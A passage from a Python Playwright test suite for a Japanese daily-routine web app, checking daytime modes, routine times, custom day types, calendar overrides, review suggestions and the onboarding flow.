        self.assertEqual(self.visible_says(page, "report"), [])  # 保存したときの返事も出さない
        page.evaluate("location.hash = '#home'")
        self.assertTrue(page.is_visible("#bubble-text"))  # ホームのセリフはそのまま
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#pref-lines")
        page.evaluate("location.hash = '#timer'")
        self.assertEqual(len(self.visible_says(page, "timer")), 1)

    # ---------- 毎日の時刻（D-048） ----------
    def test_routine_drives_dock_schedule_and_holidays(self):
        page = self.clock_page(9, 30, day=14)  # 土曜（休日。仕事の時刻なし）
        self.assertEqual(self.docked(page), ["wake", "breakfast"])
        page = self.clock_page(13, 0, day=14)
        self.assertNotIn("break", self.docked(page))  # 仕事のない日は休憩も出さない
        page.click("#records-more")
        self.assertEqual(len(page.query_selector_all("#records-list .sheet-row[data-record=work_start]")), 1)  # 一覧からは記録できる

    def band(self, page, band_id):
        """毎日の時刻の行を押して、下から出る画面を開く（D-157）"""
        page.click("#routine-list li[data-band=%s] button" % band_id)
        page.wait_for_selector("#routine-band", state="visible")

    def school_lines(self, key, cond):
        real = json.loads((APP_DIR / "data" / "dialogue.json").read_text(encoding="utf-8"))
        return next(c for c in real[key]["conditions"] if c["id"] == cond)["lines"]

    def test_daytime_school_names_lines_and_switch(self):
        """日中の過ごし方（D-187）：「学校」は名前が 学校・授業開始・授業終わり、一言は学校向け。設定で変えると、画面を読み直さずにその場で変わり、押したボタンの位置も動かない（D-243）"""
        page = self.clock_page(9, 0, init_script="if (!localStorage.getItem('db.prefs')) localStorage.setItem('db.prefs', JSON.stringify({ daytime: 'school' }))")
        page.goto(self.base + "real/index.html?mode=standalone")
        page.wait_for_function("dialogue !== null")
        self.assertIn("授業開始", page.text_content(".act[data-record=work_start]"))
        page.click(".act[data-record=work_start]")
        self.assertIn(page.text_content("#bubble-text"), self.school_lines("work_start", "school"))
        page.click("#records-more")
        self.assertIn("授業終わり", page.text_content("#records-list li[data-record=work_end]"))
        # 授業終わりを押すと、学校向けの一言（このあと調子を聞くので吹き出しは上書きされる）
        self.assertEqual(page.evaluate("recordTrigger('work_end')"), "record_done.school_end")
        page.click("#records-sheet-close")
        page.goto(self.base + "real/index.html?mode=standalone#schedule")
        page.wait_for_function("dialogue !== null")
        page.click("#routine-open")
        self.assertEqual(page.evaluate("document.querySelector('#routine-list li[data-band=work] .band-name').firstChild.textContent"), "学校")
        self.assertEqual(page.get_attribute("#routine-daytime [data-daytime=school]", "aria-pressed"), "true")
        page.click("#routine-tabs [data-tab=common]")
        # 「なし」にすると、仕事の行も、声掛けの一覧も、輪の色の一覧もその場で消える
        top = "document.querySelector('#routine-daytime').getBoundingClientRect().top"
        before = page.evaluate("() => { window.__same = true; document.querySelector('#routine-daytime').scrollIntoView({ block: 'center' }); return %s; }" % top)
        page.click("#routine-daytime [data-daytime=none]")
        self.assertAlmostEqual(page.evaluate(top), before, delta=1)  # 上の「仕事」の行が消えても、押したボタンは動かない（D-253）
        self.assertEqual(page.locator("#routine-list li[data-band=work]").count(), 0)
        self.assertEqual(page.locator("#ring-colors [data-ring=work]").count(), 0)
        self.assertEqual(page.locator("#call-list li[data-id^=work_]").count(), 0)
        self.assertNotIn("work_start", self.docked(page))
        page.click("#routine-daytime [data-daytime=work]")
        self.assertTrue(page.evaluate("window.__same === true"), "画面を読み直している")
        self.assertAlmostEqual(page.evaluate(top), before, delta=1)
        self.assertEqual(page.get_attribute("#routine-daytime [data-daytime=work]", "aria-pressed"), "true")
        self.assertEqual(page.get_attribute("#routine-daytime [data-daytime=school]", "aria-pressed"), "false")
        self.assertIn("仕事開始", page.text_content("#call-list li[data-id=work_start]"))
        self.assertEqual(page.evaluate("[kindOf('work_start').label, recordTrigger('work_end')]"), ["仕事開始", "record_done.work_end"])
        self.assertTrue(page.is_visible("#routine-panel"))
        self.assertEqual(page.text_content("#routine-status"), "日中の過ごし方を「仕事」にしました")
        self.assertEqual(page.evaluate("document.querySelector('#routine-list li[data-band=work] .band-name').firstChild.textContent"), "仕事")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.prefs')"))["daytime"], "work")
        # 変えた直後も、項目ごとの色で出る（2026-12-26 の報告：全部が同じ色になった）。1日の輪の色の設定と同じ
        colors = page.evaluate("""() => { const n = (x) => x.match(/--ring-(c\\d)/)[1];
          const kind = { sleep: 'sleep', work: 'work', breakfast: 'meal', lunch: 'meal', dinner: 'meal', bath: 'bath' };
          return [...document.querySelectorAll('#routine-list li[data-band]')].map((li) => [li.dataset.band, n(li.querySelector('.band-color').style.background),
            ...[...document.querySelectorAll(`#routine-strip-bar [data-band=${li.dataset.band}]`)].map((i) => n(i.style.background)), RingColors.of(kind[li.dataset.band])]); }""")
        self.assertEqual({b: set(c) for b, *c in colors}, {"sleep": {"c1"}, "breakfast": {"c3"}, "work": {"c2"}, "lunch": {"c3"}, "dinner": {"c3"}, "bath": {"c8"}})

    def test_daytime_none_hides_work_but_keeps_times(self):
        """日中の過ごし方「なし」（D-187 ③）：仕事開始・仕事終わり・休憩の時間帯・仕事の帯を出さない。保存した仕事の時刻は消さない"""
        page = self.clock_page(10, 0, "#schedule", init_script="localStorage.setItem('db.prefs', JSON.stringify({ voice: false, daytime: 'none' }))")
        self.assertIsNone(page.evaluate("Routine.timesFor(logicalDay(new Date())).work_start"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["weekday"]["work"]["start"], "09:00")
        page.click("#routine-open")
        self.assertEqual(page.locator("#routine-list li[data-band=work]").count(), 0)
        self.assertEqual(page.locator("#routine-strip-bar [data-band=work]").count(), 0)
        page.goto(self.base + "index.html?mode=standalone#set-calls")
        page.wait_for_function("dialogue !== null")
        self.assertEqual(page.locator("#call-name-work_start, #call-name-work_end").count(), 0)
        page.goto(self.base + "index.html?mode=standalone")
        page.wait_for_function("dialogue !== null")
        self.assertFalse(any(k in self.docked(page) for k in ("work_start", "work_end", "break")))
        page.click("#records-more")
        rows = page.eval_on_selector_all("#records-list .sheet-row", "els => els.map(e => e.dataset.record)")
        self.assertEqual(rows, ["wake", "breakfast", "lunch", "break", "dinner", "bath", "brush", "sleep"])

    def test_routine_defaults_are_general_and_existing_devices_keep_theirs(self):
        """毎日の時刻のはじめの値（D-187 ④⑥）：新しい端末は一般的な目安。設定を終えていて保存していない端末は、前のはじめの値を保存して変えない"""
        page = self.new_page()
        page.goto(self.base + "index.html?mode=standalone")
        self.assertIsNone(page.evaluate("localStorage.getItem('db.routine')"))
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-09'))"),
                         {"wake": "06:30", "breakfast": "07:00", "work_start": "09:00", "lunch": "12:00", "work_end": "18:00", "dinner": "19:00", "bath": "21:00", "sleep": "23:00"})
        old = self.new_page(init_script="localStorage.setItem('setup.done','1')")
        old.goto(self.base + "index.html?mode=standalone")
        self.assertEqual(old.evaluate("Routine.timesFor(parseDay('2026-11-09'))"),
                         {"wake": "07:00", "breakfast": "07:30", "work_start": "09:00", "lunch": "12:00", "work_end": "18:30", "dinner": "19:30", "bath": "22:30", "sleep": "23:30"})
        self.assertIsNotNone(old.evaluate("localStorage.getItem('db.routine')"))

    def test_day_type_per_day_in_month_view(self):
        """その日だけの区分（D-190）：月のカレンダーで選んだ日を平日（出勤）・休日（休み）にする。印「出」「休」、休みの期間の中の出勤、60日より前は消す"""
        init = "localStorage.setItem('db.routine', JSON.stringify({ breaks: [{ start: '2026-11-16', end: '2026-11-20' }], days: { '2026-08-01': 'weekday', '2026-11-12': 'bad' } }))"
        page = self.clock_page(10, 0, "#schedule", day=10, init_script=init)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["days"], {"2026-11-12": "bad"})  # 60日より前は消す（形の違うものは読まないだけ）
        page.click("#schedule-mode-month")
        page.click(".cal-cell[data-date='2026-11-14']")
        self.assertEqual(page.get_attribute("#cal-daytype [data-daytype=holiday]", "aria-pressed"), "true")
        self.assertEqual(page.text_content("#cal-daytype-status"), "")  # いつもどおりの日は何も出さない（D-203）
        page.click("#cal-daytype [data-daytype=weekday]")
        self.assertEqual(page.text_content("#cal-daytype-status"), "この日だけ平日（いつもは休日）")
        self.assertEqual(page.text_content(".cal-cell[data-date='2026-11-14'] .cal-daytype"), "出")
        self.assertEqual(page.evaluate("Routine.typeOf(parseDay('2026-11-14'))"), "weekday")
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-14')).work_start"), "09:00")
        page.click("#cal-daytype [data-daytype=holiday]")
        self.assertEqual(page.text_content("#cal-daytype-status"), "")
        self.assertEqual(page.locator(".cal-cell[data-date='2026-11-14'] .cal-daytype").count(), 0)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["days"], {})
        # いつもは平日の日を休みに
        page.click(".cal-cell[data-date='2026-11-11']")
        self.assertEqual(page.text_content("#cal-daytype-status"), "")
        page.click("#cal-daytype [data-daytype=holiday]")
        self.assertEqual(page.text_content(".cal-cell[data-date='2026-11-11'] .cal-daytype"), "休")
        self.assertIsNone(page.evaluate("Routine.timesFor(parseDay('2026-11-11')).work_start"))
        # 休みの期間の中の出勤日
        page.click(".cal-cell[data-date='2026-11-18']")
        self.assertEqual(page.text_content("#cal-daytype-status"), "")
        page.click("#cal-daytype [data-daytype=weekday]")
        self.assertEqual(page.evaluate("[Routine.typeOf(parseDay('2026-11-17')), Routine.typeOf(parseDay('2026-11-18'))]"), ["holiday", "weekday"])
        page.evaluate("RoutineDay.open({ id: 'wake', title: '起床', day: '2026-11-18' })")
        self.assertIn("平日（この日だけ）の時刻", page.text_content("#routine-day-base"))

    TYPED = {"weekday": {"sleep": {"start": "23:00", "min": 480}, "work": {"start": "09:00", "min": 540}, "breakfast": {"start": "07:30", "min": 30}, "lunch": {"start": "12:00", "min": 60}, "dinner": {"start": "19:00", "min": 60}, "bath": {"start": "21:00", "min": 30}},
             "holiday": {"sleep": {"start": "00:00", "min": 540}, "work": None, "breakfast": {"start": "09:30", "min": 30}, "lunch": {"start": "13:00", "min": 60}, "dinner": {"start": "19:00", "min": 60}, "bath": {"start": "21:00", "min": 30}},
             "types": [{"id": "t1", "name": "早番の日", "days": [1, 3], "pattern": {"sleep": {"start": "21:30", "min": 450}, "work": {"start": "07:00", "min": 540}, "breakfast": {"start": "05:30", "min": 30}, "lunch": {"start": "11:00", "min": 45}, "dinner": {"start": "18:00", "min": 60}, "bath": None}}],
             "holidays": [0, 6], "publicHolidays": True, "breaks": [{"start": "2026-11-18", "end": "2026-11-18"}], "days": {"2026-11-12": "t1", "2026-11-14": "t1", "2026-11-16": "weekday", "2026-11-13": "t9"}}

    def typed_init(self, **over):
        return "localStorage.setItem('db.routine', %s);" % json.dumps(json.dumps({**self.TYPED, **over}, ensure_ascii=False))

    def test_added_type_decides_times_of_its_days(self):
        """足した型（D-251）：曜日で決まり、祝日と休みの期間は休日が先。その日だけの区分はさらに先。睡眠は起きる日の型で決まる。予定・記録・声掛け・控えも型の時刻"""
        page = self.clock_page(10, 0, init_script=self.typed_init())
        kinds = page.evaluate("Object.fromEntries(Array.from({ length: 16 }, (_, i) => `2026-11-${String(9 + i).padStart(2, '0')}`).map((d) => [d.slice(8), Routine.typeOf(parseDay(d))]))")
        self.assertEqual(kinds, {"09": "t1", "10": "weekday", "11": "t1", "12": "t1", "13": "weekday", "14": "t1", "15": "holiday", "16": "weekday", "17": "weekday", "18": "holiday",
                                 "19": "weekday", "20": "weekday", "21": "holiday", "22": "holiday", "23": "holiday", "24": "weekday"})  # 13 は無い型なので読まない。23 は祝日の月曜
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-10'))"),
                         {"wake": "07:00", "breakfast": "07:30", "work_start": "09:00", "lunch": "12:00", "work_end": "18:00", "dinner": "19:00", "bath": "21:00", "sleep": "21:30"})  # 次の日が早番
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-09'))"),
                         {"wake": "05:00", "breakfast": "05:30", "work_start": "07:00", "lunch": "11:00", "work_end": "16:00", "dinner": "18:00", "bath": None, "sleep": "23:00"})
        self.assertEqual(page.evaluate("[Routine.lengthFor(parseDay('2026-11-09'), 'lunch'), Routine.lengthFor(parseDay('2026-11-10'), 'lunch')]"), [45, 60])
        self.assertEqual(page.evaluate("[plannedMinutes(new Date()).lunch, plannedMinutes(new Date()).bath]"), [660, None])  # ホームの記録ボタン
        self.assertEqual(page.evaluate("Object.entries(Voice.plan(new Date())).filter(([k]) => k.includes('lunch') || k.includes('bath')).map(([k, v]) => [k, hm(new Date(v.at))])"), [["meal:2026-11-09:lunch", "11:30"]])  # 昼食は30分後
        rows = page.evaluate("Sync.payload().routine")
        self.assertEqual([r[0] for r in rows[:5]], ["平日", "休日", "早番の日", "早番の日の曜日", "休日の曜日"])
        self.assertEqual((rows[2], rows[3][1]), (["早番の日", "05:00", "05:30", "07:00", "11:00", "16:00", "18:00", "なし", "21:30"], "月・水"))
        self.assertEqual(rows[7], ["この日だけの区分", "2026-11-12 早番の日・2026-11-14 早番の日・2026-11-16 平日"])
        self.assertEqual(page.evaluate("[callTimes('lunch', 0), callTimes('bath', 30), callTimes('dinner', 0), callTimes('sleep', 0)]"),
                         ["平日 12:00・休日 13:00・早番の日 11:00 ", "平日と休日 21:30 ", "平日と休日 19:00・早番の日 18:00 ", "翌朝が平日 23:00・休日 00:00・早番の日 21:30 "])
        page.evaluate("RoutineDay.open({ id: 'wake', title: '起床', day: '2026-11-09' })")
        self.assertEqual(page.text_content("#routine-day-base"), "早番の日の時刻：05:00")

    def test_broken_types_are_not_read(self):
        """形の違う型・4つめからは読まない。同じ曜日は先の型が取る。型のない保存（前の版）はそのまま読める"""
        bad = [{"id": "x", "name": "だめ"}, {"id": "t2", "name": "  "}, {"id": "t1", "name": "一", "days": [1, 1, 9, "2"]}, {"id": "t1", "name": "同じ番号"},
               {"id": "t2", "name": "とても長い名前の型です", "days": [1, 2]}, {"id": "t3", "name": "三"}, {"id": "t4", "name": "四"}]
        page = self.clock_page(10, 0, init_script=self.typed_init(types=bad))
        self.assertEqual(page.evaluate("Routine.load().types.map((t) => [t.id, t.name, t.days, Object.keys(t.pattern).length])"), [["t1", "一", [1], 6], ["t2", "とても長い名前の", [2], 6], ["t3", "三", [], 6]])
        old = {k: v for k, v in self.TYPED.items() if k not in ("types", "days")}
        page = self.clock_page(10, 0, init_script="localStorage.setItem('db.routine', %s);" % json.dumps(json.dumps(old)))
        self.assertEqual(page.evaluate("[Routine.load().types, Routine.typeOf(parseDay('2026-11-09')), callTimes('lunch', 0)]"), [[], "weekday", "平日 12:00・休日 13:00 "])

    def test_type_is_added_edited_and_deleted_in_times_panel(self):
        """型を足すと平日の時刻を写して開き、曜日はほかの区分から移る。名前の変更・削除（取り消せる）"""
        page = self.clock_page(10, 0, "#schedule", init_script=self.typed_init(types=[], days={}))
        page.click("#routine-open")
        tabs = lambda: page.eval_on_selector_all("#routine-modes [aria-pressed]", "els => els.map((e) => [e.textContent, e.getAttribute('aria-pressed')])")
        days = lambda: page.eval_on_selector_all("#routine-holidays button[aria-pressed=true]", "els => els.map((e) => e.textContent).join('')")
        saved = lambda: json.loads(page.evaluate("localStorage.getItem('db.routine')"))
        self.assertEqual((tabs(), page.text_content("#routine-holidays-label"), days()), ([["平日", "true"], ["休日", "false"]], "曜日", "月火水木金"))
        self.assertTrue(page.is_hidden("#routine-type-edit"))
        last = lambda: page.eval_on_selector("#routine-modes", "e => [e.lastElementChild.id, e.lastElementChild.textContent, e.lastElementChild.hasAttribute('aria-pressed')]")
        self.assertEqual((last(), page.text_content("#routine-panel-title")), (["routine-type-add", "＋ パターンを追加", False], "テンプレートの時刻設定"))  # 区分のいちばん右（D-254）
        page.click("#routine-type-add")
        self.assertEqual(page.text_content("#routine-type-title"), "パターンを追加")
        page.click("#routine-type-save")
        self.assertEqual(page.text_content("#routine-type-status"), "名前を入力してください")
        page.fill("#routine-type-name", "休日")
        page.click("#routine-type-save")
        self.assertEqual(page.text_content("#routine-type-status"), "「休日」はもうあります。別の名前にしてください")
        page.fill("#routine-type-name", "早番の日")
        for w in ("月曜日", "土曜日"):
            page.click(f"#routine-type-days [aria-label={w}]")
        page.click("#routine-type-save")
        self.assertTrue(page.is_hidden("#routine-type"))
        self.assertEqual((tabs(), page.text_content("#routine-holidays-label"), days()), ([["平日", "false"], ["休日", "false"], ["早番の日", "true"]], "曜日", "月土"))
        self.assertEqual(page.text_content("#routine-status"), "「早番の日」を追加しました")
        self.assertEqual(last()[0], "routine-type-add")
        r = saved()
        self.assertEqual((r["types"][0]["days"], r["holidays"], r["types"][0]["pattern"]), ([1, 6], [0], r["weekday"]))
        # 違う時刻だけ直す。平日は変わらない
        page.click("#routine-list [data-band=work] button")
        page.fill("#routine-band-start", "07:00")
        self.assertEqual(page.text_content("#routine-band-name"), "仕事（早番の日）")
        page.click("#routine-band-close")
        self.assertEqual([saved()["types"][0]["pattern"]["work"]["start"], saved()["weekday"]["work"]["start"]], ["07:00", "09:00"])
        page.click("#routine-holidays [aria-label=日曜日を早番の日にする]")
        self.assertEqual((saved()["holidays"], saved()["types"][0]["days"], page.text_content("#routine-status")), ([], [0, 1, 6], "日曜日を「早番の日」にしました"))
        page.click("#routine-mode-holiday")
        page.click("#routine-holidays [aria-label=土曜日を休日にする]")
        self.assertEqual((saved()["holidays"], saved()["types"][0]["days"]), ([6], [0, 1]))
        # 名前の変更と削除。その日だけこの型にした日も、いつもの区分に戻る
        page.evaluate("Routine.setDayType(parseDay('2026-11-12'), 't1')")
        page.click("#routine-modes [data-type=t1]")
        page.click("#routine-type-edit")
        self.assertEqual((page.text_content("#routine-type-title"), page.input_value("#routine-type-name"), page.is_hidden("#routine-type-new")), ("名前の変更・削除", "早番の日", True))
        page.fill("#routine-type-name", "朝番の日")
        page.click("#routine-type-save")
        self.assertEqual(tabs()[2], ["朝番の日", "true"])
        page.click("#routine-type-edit")
        page.click("#routine-type-delete")
        self.assertEqual((tabs(), saved()["types"], saved()["days"]), ([["平日", "true"], ["休日", "false"]], [], {}))
        self.assertIn("「朝番の日」を削除しました", page.text_content("#schedule-toast"))
        page.click("#schedule-toast .undo")
        self.assertEqual((tabs()[2], saved()["types"][0]["days"], saved()["days"]), (["朝番の日", "true"], [0, 1], {"2026-11-12": "t1"}))

    def test_at_most_three_types_and_long_names_fit(self):
        """型は3つまで。長い名前が並んでも、横にはみ出さず、どれも 44px 以上で押せる（毎日の時刻と「月」）"""
        types = [{**self.TYPED["types"][0], "id": f"t{i}", "name": n, "days": []} for i, n in ((1, "早番と夜勤の日日"), (2, "在宅勤務のある日"), (3, "アルバイトの日だ"))]
        for size in ((320, 568), (393, 852)):
            page = self.clock_page(10, 0, "#schedule", size=size, init_script=self.typed_init(types=types, days={}))
            page.click("#routine-open")
            self.assertTrue(page.is_hidden("#routine-type-add"))
            page.click("#routine-modes [data-type=t3]")
            page.click("#schedule-mode-month")
            for sel, n in (("#routine-modes [aria-pressed]", 5), ("#cal-daytype button", 5)):
                got = page.eval_on_selector_all(sel, "els => els.map((e) => { const r = e.getBoundingClientRect(); return r.width >= 44 && r.height >= 44 && r.left >= 0 && r.right <= innerWidth && e.scrollWidth <= e.clientWidth; })")
                self.assertEqual(got, [True] * n, (size, sel))
            self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), size[0])
            page.close()

    def test_day_type_can_be_added_type_in_month_view(self):
        """「月」の「この日の区分」で、足した型を選べる（D-251）。印は名前の1文字め、型の日を平日にしたら「平」"""
        page = self.clock_page(10, 0, "#schedule", init_script=self.typed_init(days={}))
        page.click("#schedule-mode-month")
        page.click(".cal-cell[data-date='2026-11-12']")
        self.assertEqual(page.eval_on_selector_all("#cal-daytype button", "els => els.map((e) => e.textContent)"), ["平日", "休日", "早番の日"])
        page.click("#cal-daytype [data-daytype=t1]")
        self.assertEqual((page.text_content("#cal-daytype-status"), page.text_content(".cal-cell[data-date='2026-11-12'] .cal-daytype")), ("この日だけ早番の日（いつもは平日）", "早"))
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-12')).work_start"), "07:00")
        page.click(".cal-cell[data-date='2026-11-11']")
        self.assertEqual((page.get_attribute("#cal-daytype [data-daytype=t1]", "aria-pressed"), page.text_content("#cal-daytype-status")), ("true", ""))
        page.click("#cal-daytype [data-daytype=weekday]")
        self.assertEqual((page.text_content("#cal-daytype-status"), page.text_content(".cal-cell[data-date='2026-11-11'] .cal-daytype")), ("この日だけ平日（いつもは早番の日）", "平"))
        page.click(".cal-cell[data-date='2026-11-23']")
        self.assertEqual(page.get_attribute("#cal-daytype [data-daytype=holiday]", "aria-pressed"), "true")

    def test_review_suggestion_uses_added_type(self):
        """毎日の時刻の見直し（D-159）は、足した型の日なら、その型の時刻を直す"""
        rec = {f"2026-11-{d:02d}": {"lunch": {"time": "12:30", "at": 1}} for d in (4, 6, 9)}
        page = self.clock_page(14, 0, "#summary", init_script=self.typed_init(types=[{**self.TYPED["types"][0], "days": [1, 3, 5]}], days={}) + "localStorage.setItem('db.records', %s);" % json.dumps(json.dumps(rec)))
        page.wait_for_selector("#routine-review-list li", timeout=3_000)
        self.assertIn("早番の日・昼食 11:00 → 12:30", page.text_content("#routine-review-list"))
        page.click(".routine-review-change")
        r = json.loads(page.evaluate("localStorage.getItem('db.routine')"))
        self.assertEqual([r["types"][0]["pattern"]["lunch"], r["weekday"]["lunch"]["start"]], [{"start": "12:30", "min": 45}, "12:00"])

    LUNCH = """(o) => localStorage.setItem('db.records', JSON.stringify(Object.fromEntries(Object.entries(o).map(([d, t]) => [d, { lunch: { time: t, at: 1 } }]))))"""

    def test_review_counts_last_five_days_of_each_type(self):
        """見直しの提案は、区分ごとに直近の5日のうち3日以上ずれたら出す（D-255）。週に1日の型なら3週目に出る"""
        page = self.clock_page(14, 0, "#summary", day=10, init_script=self.typed_init(types=[{**self.TYPED["types"][0], "days": [2]}], breaks=[], days={}, publicHolidays=False))  # 火曜だけ早番（昼食 11:00）
        got = lambda **over: (page.evaluate(self.LUNCH, {**{d: "11:00" for d in ("2026-10-13", "2026-10-20", "2026-10-27")}, **{k.replace("_", "-")[1:]: v for k, v in over.items()}}),
                              [(x["type"], x["id"], x["value"], x["count"]) for x in page.evaluate("Summary.suggestions()")])[1]
        late = "12:30"
        self.assertEqual(got(_2026_11_03=late, _2026_11_10=late), [])  # 2日だけ
        self.assertEqual(got(_2026_10_27=late, _2026_11_03=late, _2026_11_10=late), [("t1", "lunch", "12:30", 3)])
        self.assertEqual(got(_2026_10_06=late, _2026_10_13=late, _2026_10_20=late, _2026_11_03="11:00", _2026_11_10="11:00"), [])  # 直近の5日には2日しかない
        # 今日は、記録するまで数えない（記録したら、いちばん古い日が外れる）
        self.assertEqual(got(_2026_10_06=late, _2026_10_20=late, _2026_11_03=late), [("t1", "lunch", "12:30", 3)])
        self.assertEqual(got(_2026_10_06=late, _2026_10_20=late, _2026_11_03=late, _2026_11_10="11:00"), [])
        # ほかの区分の日は混ぜない。平日は平日の時刻（12:00）と比べる。向きが違うずれも足さない
        self.assertEqual(got(_2026_11_03=late, _2026_11_10=late, _2026_11_09="13:30", _2026_11_06="13:30"), [])
        self.assertEqual(got(_2026_10_27="09:30", _2026_11_03=late, _2026_11_10=late), [])
        # 8週間より前は見ない（曜日を決めていない型で、使った日が離れているとき）
        page.evaluate("() => { const r = Routine.load(); r.types[0].days = []; r.days = Object.fromEntries(['2026-09-15', '2026-09-16', '2026-11-10'].map((d) => [d, 't1'])); r.since = {}; Routine.save(r, true); }")
        self.assertEqual(got(_2026_09_15=late, _2026_09_16=late, _2026_11_10=late), [])
        page.evaluate("() => { const r = Routine.load(); r.days['2026-09-17'] = 't1'; r.days['2026-09-18'] = 't1'; Routine.save(r, true); }")
        self.assertEqual(got(_2026_09_16=late, _2026_09_17=late, _2026_11_10=late), [("t1", "lunch", "12:30", 3)])

    def test_review_counts_only_after_times_or_days_changed(self):
        """時刻・曜日を変えた、型を足したときは、そのあとの記録だけを数える（D-255。過ぎた日の区分は今の設定から出すため）。取り消したら前のとおりに数える"""
        page = self.clock_page(14, 0, "#summary", day=10, init_script=self.typed_init(types=[{**self.TYPED["types"][0], "days": [2]}], breaks=[], days={}, publicHolidays=False))
        page.evaluate(self.LUNCH, {**{d: "12:30" for d in ("2026-10-27", "2026-11-03", "2026-11-10")}, **{d: "12:00" for d in ("2026-10-28", "2026-11-04", "2026-11-05", "2026-11-06", "2026-11-09")}})
        got = lambda: [(x["type"], x["id"]) for x in page.evaluate("Summary.suggestions()")]
        edit = lambda js: page.evaluate("(js) => { window.before = Routine.load(); const r = Routine.load(); new Function('r', js)(r); Routine.save(r); }", js)
        undo = lambda: page.evaluate("Routine.save(window.before, true)")
        self.assertEqual(got(), [("t1", "lunch")])
        edit("r.types[0].pattern.lunch.start = '10:30'")  # 時刻を変えた項目だけ数え直す
        self.assertEqual((got(), page.evaluate("Object.keys(Routine.load().since)")), ([], ["t1|lunch"]))
        undo()
        self.assertEqual(got(), [("t1", "lunch")])
        for js in ("r.types[0].pattern.dinner.start = '17:00'", "r.weekday.lunch.start = '12:15'", "r.days['2026-11-20'] = 't1'"):  # ほかの項目・ほかの区分・これからの日は関係ない
            edit(js)
            self.assertEqual(got(), [("t1", "lunch")], js)
            undo()
        edit("Routine.putWeekday(r, 3, 't1')")  # 水曜も早番に
        self.assertEqual(got(), [])
        undo()
        edit("Routine.addType(r, '遅番の日', [1, 4, 5], r.types[0].pattern)")  # 月・木・金は 12:00 に食べていた。昼食 11:00 の型を足しても、前の記録とは比べない
        self.assertEqual(got(), [("t1", "lunch")])
        undo()
        # 前の版の控え（since がない）は、最後に保存した時から数える。1つ直しても、ほかの項目はその時のまま
        page.evaluate("() => { const r = Routine.load(); r.since = null; r.updatedAt = new Date(2026, 9, 27, 12, 0).getTime(); Routine.save(r, true); }")
        self.assertEqual(got(), [("t1", "lunch")])
        edit("r.weekday.bath.start = '22:00'")
        self.assertEqual((got(), page.evaluate("[Routine.countFrom('t1', 'lunch'), Routine.countFrom('weekday', 'bath')].map((t) => new Date(t).getDate())")), ([("t1", "lunch")], [27, 10]))
        page.evaluate("() => { const r = Routine.load(); r.since = null; r.updatedAt = new Date(2026, 9, 27, 13, 0).getTime(); Routine.save(r, true); }")
        self.assertEqual(got(), [])

    def test_setup_asks_days_that_differ(self):
        """初期設定の最後（D-251）：だいたい同じならそのまま始まる。変わる日があれば、もう1画面で休日の時刻と新しい型を直せる。先の時刻を写しておき、違う所だけ変わる"""
        page, calls = self.setup_page()
        self.setup_to_level(page)
        for now in ("sleep", "day", "meal"):
            self.setup_next(page, now)
        self.setup_next(page, "vary")
        self.assertEqual((page.text_content("#setup-vary [aria-pressed=true]"), page.text_content("#setup-start"), page.text_content("#setup-status")), ("だいたい同じ", "通知をオンにして始める", "次に出る確認で「許可」を押してください"))
        page.click("#setup-vary [data-vary=yes]")
        self.assertEqual((page.text_content("#setup-start"), page.evaluate("Setup.flow().at(-1)")), ("次へ", "types"))
        self.setup_next(page, "types")
        shown = lambda: page.eval_on_selector_all("#onboard-setup [data-diff]", "els => els.filter((e) => !e.hidden).map((e) => [e.dataset.diff, e.querySelector('.diff-time').textContent, e.classList.contains('same')])")
        self.assertEqual(shown(), [["wake", "6:30", True], ["breakfast", "7:00", True], ["lunch", "12:00", True], ["dinner", "19:00", True], ["sleep", "23:00", True]])  # 朝から夜の順（D-252）。休日は仕事なし。ふつうは入浴を聞かない
        opened = lambda: page.eval_on_selector_all("#onboard-setup [data-diff]", "els => els.filter((e) => e.querySelector('.diff-edit').checkVisibility()).map((e) => e.dataset.diff)")

        def fill(id, value):  # 押した行だけ − 時刻 ＋ になる（D-252）
            if opened() != [id]:
                page.click(f"[data-diff={id}] .diff-row")
            self.assertEqual(opened(), [id])
            page.fill(f"[data-diff={id}] input", value)

        self.assertEqual(opened(), ["wake"])
        fill("wake", "09:00")
        self.assertEqual([x for x in shown() if not x[2]], [["wake", "9:00", False], ["breakfast", "9:30", False]])  # 朝食は起床の30分後についてくる
        self.assertEqual(page.text_content("[data-diff=breakfast] small"), "平日 7:00")  # 直した行には平日の時刻を添える
        self.assertEqual(page.get_attribute("[data-diff=breakfast] .diff-row", "aria-label"), "朝食 9:30（平日は7:00）。直す")
        page.click("[data-diff=wake] [aria-label='起床を1時間遅く']")
        page.click("[data-diff=wake] [aria-label='起床を1時間早く']")
        self.assertEqual(shown()[0], ["wake", "9:00", False])
        fill("sleep", "08:45")
        page.click("#setup-start")
        self.assertIn("1〜16時間にしてください", page.text_content("#setup-status"))
        fill("sleep", "00:30")
        page.click("#setup-kind [data-kind=type]")
        self.assertEqual([x[0] for x in shown()], ["wake", "breakfast", "work_start", "lunch", "work_end", "dinner", "sleep"])
        self.assertTrue(all(x[2] for x in shown()))  # 休日で直した分は写らない
        page.click("#setup-start")
        self.assertEqual(page.text_content("#setup-status"), "名前を入力してください")
        page.fill("#setup-type-name", "早番の日")
        page.click("#setup-type-days [data-day='1']")
        page.click("#setup-type-days [data-day='6']")
        fill("wake", "05:00")
        fill("work_start", "07:00")
        fill("work_end", "16:00")
        # 開いていない方の時刻がおかしいときは、そちらを開いて理由を出す
        fill("sleep", "04:30")
        page.click("#setup-kind [data-kind=holiday]")
        page.click("#setup-start")
        self.assertEqual(page.get_attribute("#setup-kind [data-kind=type]", "aria-pressed"), "true")
        self.assertIn("1〜16時間にしてください", page.text_content("#setup-status"))
        fill("sleep", "23:00")
        self.assertIsNone(page.evaluate("localStorage.getItem('db.routine')"))
        page.click("#setup-start")
        page.wait_for_function("document.body.dataset.state === 'ready'", timeout=10_000)
        r = json.loads(page.evaluate("localStorage.getItem('db.routine')"))
